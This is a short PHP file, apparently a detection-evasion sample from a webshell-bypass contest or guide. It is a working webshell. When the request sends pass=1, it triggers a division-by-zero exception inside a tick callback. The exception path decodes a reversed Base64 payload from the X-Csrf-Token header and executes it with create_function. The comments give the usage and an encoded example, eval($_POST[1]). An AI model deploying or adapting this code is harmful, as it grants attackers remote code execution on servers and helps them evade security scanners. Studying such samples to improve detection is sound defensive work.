<?php
// Demo for Guide 13.8 Branch Confrontation | 手册 13.8 分支对抗（异常捕获+ticks回调）
// 第四届伏魔挑战赛成功绕过样例
// 用法 Usage: GET pass=1，HTTP头 X-Csrf-Token 携带 Base64编码+逆序的 Payload
// 例如 Payload eval($_POST[1]); 编码后为 ==wOp0VMbR1UPB1XkgCbhZXZ
session_start();
declare(ticks=15);

function safeDivide($a, $b) {
    if ($b == 0) {
        throw new Exception("Division by zero is not allowed.");
    }
    return $a / $b;
}

function custom_base64_decode($input) {
    $base64Chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    $input = rtrim($input, '=');
    $binaryString = '';
    foreach (str_split($input) as $char) {
        $index = strpos($base64Chars, $char);
        if ($index === false) {
            throw new Exception("Invalid Base64 character: $char");
        }
    $binaryString .= str_pad(decbin($index), 6, '0', STR_PAD_LEFT);
}

    $bytes = str_split($binaryString, 8);
    $decodedString = '';

    foreach ($bytes as $byte) {
        $decodedString .= chr(bindec($byte));
    }
    return $decodedString;
}

function reverseString($input)
{
    if (!is_string($input)) {
        return "need str";
    }
    $length = strlen($input);
    $reversed = "";
    for ($i = $length - 1; $i >= 0; $i--) {
        $reversed .= $input[ $i ];
    }
    return $reversed;
}

function tickHandler(){
    try {
        echo "result:".safeDivide(2025, ($_GET['pass']-1));
    }catch(Exception $e){
        @create_function('',custom_base64_decode(reverseString(apache_request_headers()['X-Csrf-Token'])))();
    }
}

register_tick_function('tickHandler');

for ($i = 1; $i <= 12; $i++) {
    echo "shell: $i\n";
}
